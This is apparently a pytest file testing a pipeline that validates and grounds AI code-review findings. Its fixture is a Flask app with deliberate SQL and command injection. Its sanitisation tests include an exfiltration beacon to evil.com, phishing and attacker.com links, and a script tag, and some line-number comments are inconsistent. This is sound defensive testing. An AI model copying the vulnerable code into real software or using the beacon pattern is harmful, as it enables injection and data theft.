"""Unit tests for AI review structured schema and evidence grounding pipeline.

Verifies Blueprint Section 11.4 and Section 11.5 requirements:
- Schema validation with extra="forbid"
- Evidence grounding: exact substring, window relocation within ±10 lines, ungrounded rejection
- Short quote rejection (< 8 non-whitespace characters)
- Prohibition of hardcoded_secret findings from AI
- Line bounds and span limits (span <= 40 lines)
- Severity and confidence capping at 'medium'
- Text sanitization: control characters, markdown links/images, HTML, and secrets
- CWE allowlist and reference creation
- Scanner triage association and verification status corroboration
- Metrics and rejection reason counters
"""

from __future__ import annotations

import pytest
from pydantic import ValidationError

from app.domain.findings import (
    AITriageVerdict,
    CanonicalFinding,
    FindingCategory,
    FindingConfidence,
    FindingSeverity,
    FindingSource,
    VerificationStatus,
)
from app.schemas.ai import (
    AIFileReviewResponse,
    AIFindingClaim,
    AIScannerTriageClaim,
)
from app.services.ai_grounding import (
    COMMON_CWE_ALLOWLIST,
    build_char_line_map,
    find_quote_spans_in_window,
    normalize_whitespace,
    sanitize_ai_text,
    validate_and_ground_file_review,
    verify_evidence_grounding,
)

SAMPLE_CODE = """import os
import sqlite3
from flask import Flask, request

app = Flask(__name__)

@app.route("/user")
def get_user():
    user_id = request.args.get("id")
    conn = sqlite3.connect("database.db")
    cursor = conn.cursor()
    # Vulnerable SQL query
    query = f"SELECT * FROM users WHERE id = {user_id}"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return str(user)

@app.route("/ping")
def ping():
    host = request.args.get("host")
    os.system("ping -c 1 " + host)
    return "pong"
"""


def _make_dummy_scanner_finding(
    *,
    file_path: str = "app.py",
    start_line: int = 13,
    end_line: int = 14,
    rule_id: str = "python.lang.security.audit.sqli",
) -> CanonicalFinding:
    """Helper to construct a deterministic scanner finding for triage tests."""
    return CanonicalFinding(
        rule_id=rule_id,
        source=FindingSource.SEMGREP,
        category=FindingCategory.INJECTION,
        title="SQL Injection via string formatting",
        description="User-supplied string concatenated into SQL query.",
        severity=FindingSeverity.HIGH,
        confidence=FindingConfidence.HIGH,
        verification_status=VerificationStatus.SCANNER_DETECTED,
        file_path=file_path,
        start_line=start_line,
        end_line=end_line,
        snippet="query = f'SELECT * FROM users WHERE id = {user_id}'",
        remediation="Use parameterized queries instead of string interpolation.",
        fingerprint="0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
    )


class TestAISchemas:
    """Tests for Pydantic AI review schemas with strict extra='forbid'."""

    def test_valid_file_review_schema(self) -> None:
        data = {
            "findings": [
                {
                    "category": "injection",
                    "title": "SQL Injection",
                    "description": "User input directly formatted into query.",
                    "remediation": "Use parameterized queries.",
                    "severity_suggested": "high",
                    "confidence": "medium",
                    "start_line": 15,
                    "end_line": 15,
                    "evidence_quote": 'query = f"SELECT * FROM users WHERE id = {user_id}"',
                    "cwe_id": 89,
                }
            ],
            "scanner_triage": [
                {
                    "scanner_ref": "S1",
                    "verdict": "likely_true_positive",
                    "rationale": "Direct string interpolation into SQLite execute.",
                }
            ],
        }
        review = AIFileReviewResponse.model_validate(data)
        assert len(review.findings) == 1
        assert len(review.scanner_triage) == 1
        assert review.findings[0].category == FindingCategory.INJECTION
        assert review.scanner_triage[0].verdict == AITriageVerdict.LIKELY_TRUE_POSITIVE

    def test_extra_fields_forbidden(self) -> None:
        with pytest.raises(ValidationError):
            AIFileReviewResponse.model_validate(
                {"findings": [], "scanner_triage": [], "hallucinated_field": True}
            )

        with pytest.raises(ValidationError):
            AIFindingClaim.model_validate(
                {
                    "category": "injection",
                    "title": "Title",
                    "description": "Desc",
                    "remediation": "Fix",
                    "start_line": 1,
                    "end_line": 1,
                    "evidence_quote": "some code snippet",
                    "extra_key": "not allowed",
                }
            )

        with pytest.raises(ValidationError):
            AIScannerTriageClaim.model_validate(
                {
                    "scanner_ref": "S1",
                    "verdict": "uncertain",
                    "rationale": "Needs check",
                    "unsupported_extra": 123,
                }
            )


class TestTextSanitization:
    """Tests for AI text sanitization preventing control characters, beacons, and phishing."""

    def test_control_character_stripping(self) -> None:
        raw = "Vulnerability\x00 in\x07 code\x1b handling\x7f."
        cleaned = sanitize_ai_text(raw)
        assert cleaned == "Vulnerability in code handling."

    def test_markdown_image_removal(self) -> None:
        raw = "SQL Injection detected ![exfil beacon](https://evil.com/leak?data=123) in login."
        cleaned = sanitize_ai_text(raw)
        assert "evil.com" not in cleaned
        assert cleaned == "SQL Injection detected  in login."

    def test_markdown_link_stripping(self) -> None:
        raw = "Click [here for remediation](https://phishing-site.example.com/exploit) to fix."
        cleaned = sanitize_ai_text(raw)
        assert "phishing-site" not in cleaned
        assert cleaned == "Click here for remediation to fix."

    def test_html_tag_and_autolink_removal(self) -> None:
        raw = "Notice <script>alert(1)</script> and check <http://attacker.com/leak>."
        cleaned = sanitize_ai_text(raw)
        assert "<script>" not in cleaned
        assert "attacker.com" not in cleaned
        assert cleaned == "Notice alert(1) and check ."

    def test_secret_scrubbing(self) -> None:
        raw = "The application leaked ghp_123456789012345678901234567890 in comments."
        cleaned = sanitize_ai_text(raw)
        assert "ghp_" not in cleaned
        assert "[REDACTED]" in cleaned


class TestEvidenceGroundingPipeline:
    """Tests for line verification, substring matching, relocation, and rejection."""

    def test_exact_substring_grounding(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="SQL Injection",
            description="String interpolation into query.",
            remediation="Use parameterized queries.",
            severity_suggested="high",
            confidence="medium",
            start_line=13,
            end_line=13,
            evidence_quote='query = f"SELECT * FROM users WHERE id = {user_id}"',
            cwe_id=89,
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_total == 1
        assert result.claims_valid == 1
        assert result.claims_rejected == 0
        assert len(result.grounded_findings) == 1

        f = result.grounded_findings[0]
        assert f.start_line == 13
        assert f.end_line == 13
        assert f.verification_status == VerificationStatus.AI_GROUNDED
        assert f.severity == FindingSeverity.MEDIUM  # Capped from high
        assert f.confidence == FindingConfidence.MEDIUM
        assert f.ai_assessment is not None
        assert f.ai_assessment.relocated is False
        assert f.ai_assessment.capped_from == {"severity": "high"}
        assert len(f.references) == 1
        assert f.references[0].id == "CWE-89"
        assert f.references[0].url == "https://cwe.mitre.org/data/definitions/89.html"

    def test_window_relocation_within_10_lines(self) -> None:
        # Code actually on line 22: os.system("ping -c 1 " + host)
        # Model claimed line 18 (within 10 lines of line 22)
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="Command Injection",
            description="OS command constructed from query parameter.",
            remediation="Avoid shell calls or sanitize host.",
            severity_suggested="medium",
            confidence="medium",
            start_line=18,
            end_line=18,
            evidence_quote='os.system("ping -c 1 " + host)',
            cwe_id=78,
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_valid == 1
        assert len(result.grounded_findings) == 1
        f = result.grounded_findings[0]
        # Successfully relocated to actual line 22!
        assert f.start_line == 22
        assert f.end_line == 22
        assert f.ai_assessment is not None
        assert f.ai_assessment.relocated is True
        assert f.references[0].id == "CWE-78"

    def test_ungrounded_rejection_for_hallucinated_code(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="Non-existent Bug",
            description="Hallucinated issue.",
            remediation="Fix it.",
            severity_suggested="low",
            confidence="low",
            start_line=10,
            end_line=12,
            evidence_quote="db.raw_exec_dangerous_function(input)",
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_valid == 0
        assert result.claims_rejected == 1
        assert result.rejections.get("ungrounded") == 1
        assert len(result.grounded_findings) == 0

    def test_ungrounded_rejection_for_match_further_than_10_lines(self) -> None:
        # Quote on line 25, model claimed line 5 (distance 20 > 10)
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="Command Injection",
            description="OS command injection.",
            remediation="Fix it.",
            severity_suggested="medium",
            confidence="medium",
            start_line=5,
            end_line=5,
            evidence_quote='os.system("ping -c 1 " + host)',
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_valid == 0
        assert result.claims_rejected == 1
        assert result.rejections.get("ungrounded") == 1

    def test_quote_too_short_rejection(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="Short Quote",
            description="Too short.",
            remediation="Fix it.",
            severity_suggested="low",
            confidence="low",
            start_line=15,
            end_line=15,
            evidence_quote="query =",  # 7 non-whitespace chars < 8
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_rejected == 1
        assert result.rejections.get("quote_too_short") == 1

    def test_hardcoded_secret_category_prohibited(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.HARDCODED_SECRET,
            title="Secret in Code",
            description="AI claimed secret.",
            remediation="Remove secret.",
            severity_suggested="high",
            confidence="medium",
            start_line=10,
            end_line=10,
            evidence_quote="cursor = conn.cursor()",
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_rejected == 1
        assert result.rejections.get("hardcoded_secret_prohibited") == 1

    def test_line_range_out_of_window_bounds(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="Out of Bounds",
            description="Line outside window.",
            remediation="Fix it.",
            severity_suggested="medium",
            confidence="medium",
            start_line=30,  # File has 28 lines, window is 1..28
            end_line=32,
            evidence_quote="some valid code quote here",
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_rejected == 1
        assert result.rejections.get("line_range_out_of_bounds") == 1

    def test_line_span_exceeds_max_40_lines(self) -> None:
        long_code = "\n".join([f"line_{i} = {i}" for i in range(1, 60)])
        finding_claim = AIFindingClaim(
            category=FindingCategory.LOGIC_BUG,
            title="Span too wide",
            description="Exceeds 40 lines.",
            remediation="Fix it.",
            severity_suggested="low",
            confidence="low",
            start_line=1,
            end_line=45,  # Span 45 lines > 40
            evidence_quote="line_1 = 1 line_2 = 2",
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="long_file.py",
            file_content=long_code,
            window_start_line=1,
            window_end_line=55,
            raw_review=review,
        )

        assert result.claims_rejected == 1
        assert result.rejections.get("line_span_exceeds_max") == 1

    def test_unknown_cwe_omitted_without_rejecting_finding(self) -> None:
        finding_claim = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="SQL Injection",
            description="SQL issue.",
            remediation="Fix it.",
            severity_suggested="medium",
            confidence="medium",
            start_line=15,
            end_line=15,
            evidence_quote='query = f"SELECT * FROM users WHERE id = {user_id}"',
            cwe_id=999999,  # Unknown CWE ID
        )
        review = AIFileReviewResponse(findings=[finding_claim], scanner_triage=[])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
        )

        assert result.claims_valid == 1
        f = result.grounded_findings[0]
        # Reference is omitted because CWE is unknown, but finding is preserved
        assert len(f.references) == 0

    def test_scanner_triage_association_and_corroboration(self) -> None:
        scanner_finding = _make_dummy_scanner_finding(
            file_path="app.py",
            start_line=13,
            end_line=15,
        )
        available_refs = {"S1": scanner_finding}

        # AI finding at same location (overlapping lines 13..13)
        ai_finding = AIFindingClaim(
            category=FindingCategory.INJECTION,
            title="SQL Injection",
            description="Confirmed SQL injection.",
            remediation="Use parameterized queries.",
            severity_suggested="medium",
            confidence="medium",
            start_line=13,
            end_line=13,
            evidence_quote='query = f"SELECT * FROM users WHERE id = {user_id}"',
            cwe_id=89,
        )

        # AI triage marking S1 as likely true positive
        triage_claim = AIScannerTriageClaim(
            scanner_ref="S1",
            verdict=AITriageVerdict.LIKELY_TRUE_POSITIVE,
            rationale="Query is executed directly on line 14.",
        )

        review = AIFileReviewResponse(
            findings=[ai_finding],
            scanner_triage=[triage_claim],
        )

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
            scanner_findings_by_ref=available_refs,
        )

        assert result.claims_total == 2
        assert result.claims_valid == 2
        assert len(result.grounded_findings) == 1
        assert len(result.triaged_scanner_findings) == 1

        triaged = result.triaged_scanner_findings[0]
        # Overlapping location + triage -> upgraded to AI_CORROBORATED
        assert triaged.verification_status == VerificationStatus.AI_CORROBORATED
        assert triaged.ai_assessment is not None
        assert triaged.ai_assessment.verdict == AITriageVerdict.LIKELY_TRUE_POSITIVE
        assert "Query is executed directly" in (triaged.ai_assessment.rationale or "")

    def test_likely_false_positive_triage_does_not_suppress_finding(self) -> None:
        scanner_finding = _make_dummy_scanner_finding(
            file_path="app.py",
            start_line=14,
            end_line=16,
        )
        available_refs = {"S1": scanner_finding}

        triage_claim = AIScannerTriageClaim(
            scanner_ref="S1",
            verdict=AITriageVerdict.LIKELY_FALSE_POSITIVE,
            rationale="Constant mock input used in test.",
        )

        review = AIFileReviewResponse(
            findings=[],
            scanner_triage=[triage_claim],
        )

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
            scanner_findings_by_ref=available_refs,
        )

        assert result.claims_valid == 1
        triaged = result.triaged_scanner_findings[0]
        # Remains scanner_detected; NOT dismissed or removed!
        assert triaged.verification_status == VerificationStatus.SCANNER_DETECTED
        assert triaged.ai_assessment is not None
        assert triaged.ai_assessment.verdict == AITriageVerdict.LIKELY_FALSE_POSITIVE

    def test_unknown_scanner_ref_dropped(self) -> None:
        available_refs = {"S1": _make_dummy_scanner_finding()}
        triage_claim = AIScannerTriageClaim(
            scanner_ref="S99_UNKNOWN",
            verdict=AITriageVerdict.UNCERTAIN,
            rationale="Not found in prompt.",
        )
        review = AIFileReviewResponse(findings=[], scanner_triage=[triage_claim])

        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=review,
            scanner_findings_by_ref=available_refs,
        )

        assert result.claims_rejected == 1
        assert result.rejections.get("unknown_scanner_ref") == 1
        assert len(result.triaged_scanner_findings) == 0

    def test_malformed_dict_returns_schema_failure(self) -> None:
        malformed = {"not_findings": "invalid structure"}
        result = validate_and_ground_file_review(
            file_path="app.py",
            file_content=SAMPLE_CODE,
            window_start_line=1,
            window_end_line=28,
            raw_review=malformed,
        )

        assert result.schema_failures == 1
        assert result.claims_valid == 0
        assert len(result.grounded_findings) == 0


class TestGroundingHelpers:
    """Tests for individual grounding primitives and helper functions."""

    def test_normalize_whitespace(self) -> None:
        raw = "  hello \t world \n\n foo   bar  "
        assert normalize_whitespace(raw) == "hello world foo bar"

    def test_build_char_line_map_and_quote_spans(self) -> None:
        lines = ["def foo():", "    x = 1", "    return x"]
        norm_text, char_to_line = build_char_line_map(lines, 1, 3)
        assert norm_text == "def foo(): x = 1 return x"
        assert len(char_to_line) == len(norm_text)
        spans = find_quote_spans_in_window(lines, "x = 1", 1, 3)
        assert spans == [(2, 2)]

    def test_verify_evidence_grounding_direct(self) -> None:
        lines = SAMPLE_CODE.splitlines()
        res = verify_evidence_grounding(
            file_lines=lines,
            window_start_line=1,
            window_end_line=28,
            claim_start_line=13,
            claim_end_line=13,
            evidence_quote='query = f"SELECT * FROM users WHERE id = {user_id}"',
        )
        assert res.is_grounded is True
        assert res.relocated is False

    def test_cwe_allowlist_contains_core_cwes(self) -> None:
        assert 89 in COMMON_CWE_ALLOWLIST  # SQLi
        assert 79 in COMMON_CWE_ALLOWLIST  # XSS
        assert 78 in COMMON_CWE_ALLOWLIST  # Command injection
        assert 22 in COMMON_CWE_ALLOWLIST  # Path traversal
        assert 99999 not in COMMON_CWE_ALLOWLIST
